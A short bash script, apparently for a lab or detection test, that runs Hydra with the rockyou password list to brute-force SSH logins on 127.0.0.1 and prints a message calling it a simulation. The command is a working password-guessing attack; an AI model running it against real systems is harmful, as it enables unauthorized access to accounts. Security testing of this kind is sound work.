#!/bin/bash

# Simulate brute force attack using Hydra
hydra -l localhost -P /usr/share/wordlists/rockyou.txt ssh://127.0.0.1
echo "Brute Force attack simulation executed"
